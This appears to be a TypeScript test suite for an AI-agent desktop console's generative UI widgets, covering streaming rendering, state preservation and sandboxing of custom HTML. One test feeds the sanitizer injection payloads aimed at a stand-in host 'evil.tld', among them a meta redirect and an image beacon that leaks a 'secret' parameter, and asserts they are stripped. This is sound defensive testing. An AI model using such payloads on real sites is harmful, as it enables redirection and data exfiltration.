import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { register } from 'node:module';
import { dirname, resolve } from 'node:path';
import test from 'node:test';
import { fileURLToPath } from 'node:url';
import React from 'react';
import { renderToStaticMarkup } from 'react-dom/server';

(globalThis as { React?: unknown }).React = React;

const LOADER_FLAG = '__hi0IntelligentUiTestLoader__';
if (!(globalThis as Record<string, unknown>)[LOADER_FLAG]) {
  (globalThis as Record<string, unknown>)[LOADER_FLAG] = true;
  const assetLoaderSource = `
export async function resolve(specifier, context, nextResolve) {
  if (specifier.endsWith('?raw')) {
    return nextResolve(specifier.slice(0, -4), context);
  }
  return nextResolve(specifier, context);
}
export async function load(url, context, nextLoad) {
  if (/\\.(svg|png|webp|jpg|jpeg|ico)(\\?.*)?$/i.test(url)) {
    return { format: 'module', shortCircuit: true, source: 'export default ' + JSON.stringify(url) + ';' };
  }
  if (/\\.css(\\?.*)?$/i.test(url)) {
    return { format: 'module', shortCircuit: true, source: 'export default {};' };
  }
  return nextLoad(url, context);
}
`;
  register(
    `data:text/javascript;base64,${Buffer.from(assetLoaderSource, 'utf8').toString('base64')}`,
  );
}

const __dirname = dirname(fileURLToPath(import.meta.url));
const consoleRoot = resolve(__dirname, '..');

test('Preserved interactive state survives mid-stream token deltas, reactive AST formulas, and streaming -> completed transition without state wipe', async () => {
  const { setLocale } = await import('../src/i18n');
  const {
    compileStreamingHi0Ui,
    getHi0UiScopeState,
    resetHi0UiStateStoreForTest,
    resolveInlineHi0UiScopeKey,
    setHi0UiScopeValue,
    snapshotHi0UiDocumentWithState,
  } = await import('../src/managed-agent/intelligent-ui-compiler');
  const { IntelligentUiRenderer } = await import('../src/managed-agent/IntelligentUiRenderer');

  await setLocale('en', { persist: false, syncStorage: false });
  resetHi0UiStateStoreForTest();

  // Token chunk 1: partial streaming JSON with slider streamed in, before metric & checklist arrive
  const partialChunk1 = `{
    "id": "mortgage-sim",
    "title": "Mortgage Scenario",
    "badge": "SIMULATOR",
    "root": {
      "type": "stack",
      "children": [
        { "type": "slider", "stateKey": "principal", "label": "Loan Principal", "min": 100000, "max": 1000000, "defaultValue": 200000 },
        { "type": "metr`;

  const compiled1 = compileStreamingHi0Ui(partialChunk1, { fenceClosed: false });
  assert.equal(compiled1.ok, true);
  assert.equal(compiled1.streaming, true);
  const scopeKey = resolveInlineHi0UiScopeKey(compiled1.document, 'block-0');
  assert.equal(scopeKey, 'inline:id:mortgage-sim');

  const html1 = renderToStaticMarkup(
    React.createElement(IntelligentUiRenderer, {
      document: compiled1.document!,
      scopeKey,
      surface: 'inline',
      streaming: compiled1.streaming,
    }),
  );
  assert.match(html1, /Mortgage Scenario/);
  assert.match(html1, /200,000/);
  assert.match(html1, /data-action="pin-to-desktop"/);
  assert.match(html1, /Live UI/);

  // User drags slider mid-stream to 450,000!
  setHi0UiScopeValue(scopeKey, 'principal', 450000);
  assert.equal(getHi0UiScopeState(scopeKey).principal, 450000);

  // Token chunk 2: rest of the document finishes streaming (`fenceClosed: true`)
  const fullPayload = JSON.stringify({
    id: 'mortgage-sim',
    title: 'Mortgage Scenario',
    badge: 'SIMULATOR',
    root: {
      type: 'stack',
      children: [
        {
          type: 'slider',
          stateKey: 'principal',
          label: 'Loan Principal',
          min: 100000,
          max: 1000000,
          defaultValue: 200000,
        },
        {
          type: 'metric',
          label: 'Annual Interest (5%)',
          expression: 'principal * 0.05',
          format: 'currency',
          tone: 'info',
        },
        {
          type: 'checklist',
          stateKey: 'docs',
          label: 'Closing Checklist',
          items: [
            { id: 'income', label: 'Verify W-2', defaultChecked: true },
            { id: 'appraisal', label: 'Order appraisal', defaultChecked: false },
          ],
        },
      ],
    },
  });

  const compiledFinal = compileStreamingHi0Ui(fullPayload, { fenceClosed: true });
  assert.equal(compiledFinal.ok, true);
  assert.equal(compiledFinal.streaming, false);

  const htmlFinal = renderToStaticMarkup(
    React.createElement(IntelligentUiRenderer, {
      document: compiledFinal.document!,
      scopeKey: resolveInlineHi0UiScopeKey(compiledFinal.document, 'block-0'),
      surface: 'inline',
      streaming: false,
    }),
  );

  // User's 450,000 value is preserved (NOT reset to defaultValue 200,000), and reactive metric evaluates 450,000 * 0.05 = $22,500!
  assert.equal(getHi0UiScopeState(scopeKey).principal, 450000);
  assert.match(htmlFinal, /450,000/);
  assert.match(htmlFinal, /\$22,500/);
  assert.match(htmlFinal, /1\/2/);

  const snapForPin = snapshotHi0UiDocumentWithState(compiledFinal.document!, scopeKey);
  assert.equal(snapForPin.initialState?.principal, 450000);
  assert.deepEqual(snapForPin.initialState?.docs, ['income']);
});

test('ManagedMarkdown renders partial & complete ```hi0-ui blocks inline with Pin to Desktop, and falls back gracefully on invalid closed blocks', async () => {
  const { setLocale } = await import('../src/i18n');
  const { ManagedMarkdown } = await import('../src/managed-agent/ManagedMarkdown');

  await setLocale('zh-Hans', { persist: false, syncStorage: false });

  const streamingMd = [
    '为你生成实时容量看板：',
    '',
    '```hi0-ui',
    '{"id":"cap-card","title":"集群容量预测","root":{"type":"stack","children":[{"type":"sparkline","label":"吞吐趋势","values":[12,18,24,31],"unit":"MB/s"},{"type":"bar-chart","title":"节点负载","items":[{"label":"node-a","value":68',
  ].join('\n');

  const html = renderToStaticMarkup(React.createElement(ManagedMarkdown, { text: streamingMd }));
  assert.match(html, /集群容量预测/);
  assert.match(html, /固定到桌面/);
  assert.match(html, /实时构建/);
  assert.match(html, /<svg[^>]*class="hi0-iui__sparkline-svg"/);
  assert.match(html, /<svg[^>]*class="hi0-iui__barchart-hbar"/);

  // Closed fence with non-schema JSON falls back to normal highlighted code block
  const fallbackMd = '```hi0-ui\n{"hello":"world"}\n```';
  const fallbackHtml = renderToStaticMarkup(
    React.createElement(ManagedMarkdown, { text: fallbackMd }),
  );
  assert.match(fallbackHtml, /hi0-mmd__codeblock/);
});

test('DesktopWidgetLayer keeps Day-0 empty null invariant, renders intelligent-ui widgets, slot move controls, and Reset Pure Desktop', async () => {
  const { setLocale } = await import('../src/i18n');
  const { DesktopWidgetLayer } = await import('../src/managed-agent/DesktopWidgetLayer');
  const { DesktopEdgeSidebar } = await import('../src/managed-agent/DesktopEdgeSidebar');

  await setLocale('zh-Hans', { persist: false, syncStorage: false });

  const baseProps = {
    waylandReady: true,
    openWindowCount: 2,
    outputsCount: 4,
    onRemoveWidget: () => undefined,
    onMoveWidgetSlot: () => undefined,
    onClearWidgets: () => undefined,
    onLaunchBrowser: () => undefined,
    onLaunchTerminal: () => undefined,
    onOpenOutputs: () => undefined,
    onOpenWallpapers: () => undefined,
    onOpenSettings: () => undefined,
    onOpenAllApps: () => undefined,
    onLaunchAppById: () => undefined,
    onOpenUrl: () => undefined,
  };

  // Day-0 pure stage: 0 widgets => empty string
  assert.equal(
    renderToStaticMarkup(
      React.createElement(DesktopWidgetLayer, { ...baseProps, widgets: [] }),
    ),
    '',
  );

  // Populated stage with intelligent-ui widget + Reset Pure Desktop
  const html = renderToStaticMarkup(
    React.createElement(DesktopWidgetLayer, {
      ...baseProps,
      widgets: [
        {
          id: 'ricing-monitor',
          kind: 'intelligent-ui',
          slot: 'top-right',
          tone: 'dark',
          updatedAt: 2000,
          ui: {
            version: 1,
            id: 'ricing-monitor',
            title: 'Linux 容器算力监控',
            badge: 'LIVE',
            root: {
              type: 'stack',
              children: [
                { type: 'progress', label: '内存水位', value: 42, max: 100 },
                {
                  type: 'table',
                  filterable: true,
                  columns: [
                    { key: 'proc', label: '进程' },
                    { key: 'mem', label: 'MB', numeric: true },
                  ],
                  rows: [
                    { proc: 'chromium', mem: 312 },
                    { proc: 'foot', mem: 28 },
                  ],
                },
              ],
            },
          },
        },
      ],
    }),
  );

  assert.match(html, /data-kind="intelligent-ui"/);
  assert.match(html, /data-hi0-theme="dark"/);
  assert.match(html, /Linux 容器算力监控/);
  assert.match(html, /data-action="move-widget-slot"/);
  assert.match(html, /data-action="reset-pure-desktop"/);
  assert.match(html, /一键还原纯净桌面/);

  // DesktopEdgeSidebar Apps tab also renders 一键还原纯净桌面 when widgetCount > 0
  const sidebarHtml = renderToStaticMarkup(
    React.createElement(DesktopEdgeSidebar, {
      visible: true,
      open: true,
      defaultTab: 'apps',
      onOpenChange: () => undefined,
      outputs: [],
      unseenOutputsCount: 0,
      apps: [],
      sessions: [],
      activeSessionId: null,
      widgetCount: 1,
      onOpenOutputsBoard: () => undefined,
      onOpenOutputItem: () => undefined,
      onLaunchApp: () => undefined,
      onClearWidgets: () => undefined,
      onSelectSession: () => undefined,
      onCreateNewSession: () => undefined,
      onOpenAgentSettings: () => undefined,
      onOpenSystemSettings: () => undefined,
    }),
  );
  assert.match(sidebarHtml, /一键还原纯净桌面/);
});

test('IntelligentUiRenderer & managed-stage.css obey Cloud & Abyss Matte craft (glassBlur: 0px, 0 Sparkles, 0 eval, Token-only CSS)', () => {
  const rendererSrc = readFileSync(
    resolve(consoleRoot, 'src/managed-agent/IntelligentUiRenderer.tsx'),
    'utf8',
  );
  const compilerSrc = readFileSync(
    resolve(consoleRoot, 'src/managed-agent/intelligent-ui-compiler.ts'),
    'utf8',
  );
  const stageCss = readFileSync(
    resolve(consoleRoot, 'src/managed-agent/managed-stage.css'),
    'utf8',
  );

  assert.match(rendererSrc, /from '\.\.\/ui'/);
  assert.doesNotMatch(rendererSrc, /components\/arc|vendor\/arc/);
  assert.doesNotMatch(rendererSrc, /Sparkles|\u2728/);
  assert.doesNotMatch(compilerSrc, /\beval\s*\(|new\s+Function\b/);

  const iuiCssIdx = stageCss.indexOf('/* ── OpenAI-Style Intelligent UI');
  assert.ok(iuiCssIdx > 0, 'Expected .hi0-iui section in managed-stage.css');
  const iuiCssSlice = stageCss.slice(iuiCssIdx);
  const forbiddenBlurRe = new RegExp(
    ['backdrop', 'filter'].join('-') + '\\s*:\\s*[^;]*' + 'blur\\s*\\(',
    'i',
  );
  assert.doesNotMatch(iuiCssSlice, forbiddenBlurRe);
  assert.doesNotMatch(
    iuiCssSlice,
    /#[0-9a-fA-F]{3,8}\b/,
    '.hi0-iui CSS must use --hi0-* semantic tokens with zero hardcoded hex colors',
  );
  assert.match(iuiCssSlice, /@media\s*\(prefers-reduced-motion:\s*reduce\)/);
});

test('custom-html desktop widgets enforce strict CSP, referrerPolicy=no-referrer, and strip host-network URLs; ManagedQuestionCard & PasswordField enforce audit invariants', async () => {
  const {
    CUSTOM_WIDGET_IFRAME_CSP,
    DesktopWidgetLayer,
    buildSandboxedHtmlDoc,
    sanitizeCustomWidgetHtmlClient,
  } = await import('../src/managed-agent/DesktopWidgetLayer');

  assert.match(CUSTOM_WIDGET_IFRAME_CSP, /default-src 'none'/);
  assert.match(CUSTOM_WIDGET_IFRAME_CSP, /img-src data:/);
  assert.match(CUSTOM_WIDGET_IFRAME_CSP, /connect-src 'none'/);

  const malicious = [
    '</style></head><meta http-equiv="refresh" content="0;url=https://evil.tld">',
    '<link rel="stylesheet" href="https://evil.tld/a.css">',
    '<img src="https://evil.tld/beacon?secret=1">',
    '<img src="data:image/gif;base64,R0lGODlhAQABAAAAACw=">',
    '<div style="background-image: url(\'https://evil.tld/css\')">Safe Copy</div>',
    '<svg><image href="//evil.tld/p"/></svg>',
  ].join('');
  const cleaned = sanitizeCustomWidgetHtmlClient(malicious);
  assert.doesNotMatch(cleaned, /evil\.tld|<meta\b|<link\b|<\/style|<\/head/i);
  assert.match(cleaned, /data:image\/gif;base64/);

  const doc = buildSandboxedHtmlDoc(malicious, true);
  assert.match(doc, /http-equiv="Content-Security-Policy"/);
  assert.doesNotMatch(doc, /evil\.tld/);

  const layerMarkup = renderToStaticMarkup(
    React.createElement(DesktopWidgetLayer, {
      widgets: [
        {
          id: 'custom-1',
          kind: 'custom-html',
          slot: 'top-left',
          tone: 'dark',
          html: malicious,
          updatedAt: 1,
        },
      ],
      waylandReady: true,
      openWindowCount: 0,
      outputsCount: 0,
      onRemoveWidget: () => undefined,
      onLaunchBrowser: () => undefined,
      onLaunchTerminal: () => undefined,
      onOpenOutputs: () => undefined,
      onOpenWallpapers: () => undefined,
      onOpenSettings: () => undefined,
      onOpenAllApps: () => undefined,
      onLaunchAppById: () => undefined,
      onOpenUrl: () => undefined,
    }),
  );
  assert.match(layerMarkup, /referrerPolicy="no-referrer"/i);
  assert.match(layerMarkup, /sandbox=""/);
  assert.doesNotMatch(layerMarkup, /evil\.tld/);

  // ManagedQuestionCard enforces isTrustedPhysicalEvent across option toggle, Enter submit, answer, and decline
  const qCardSrc = readFileSync(
    resolve(consoleRoot, 'src/managed-agent/ManagedQuestionCard.tsx'),
    'utf8',
  );
  assert.match(qCardSrc, /import\s*\{\s*isTrustedPhysicalEvent\s*\}\s*from '\.\.\/agent-island\/NeedsYouTray'/);
  const guardMatches = qCardSrc.match(/isTrustedPhysicalEvent\(/g) ?? [];
  assert.ok(
    guardMatches.length >= 4,
    `Expected >= 4 isTrustedPhysicalEvent guards in ManagedQuestionCard.tsx, found ${guardMatches.length}`,
  );

  // PasswordField input prevents mid-glyph placeholder clipping against the eye button
  const pwCss = readFileSync(
    resolve(consoleRoot, 'src/components/arc/password-field/password-field.module.css'),
    'utf8',
  );
  assert.match(pwCss, /text-overflow:\s*ellipsis;/);
});
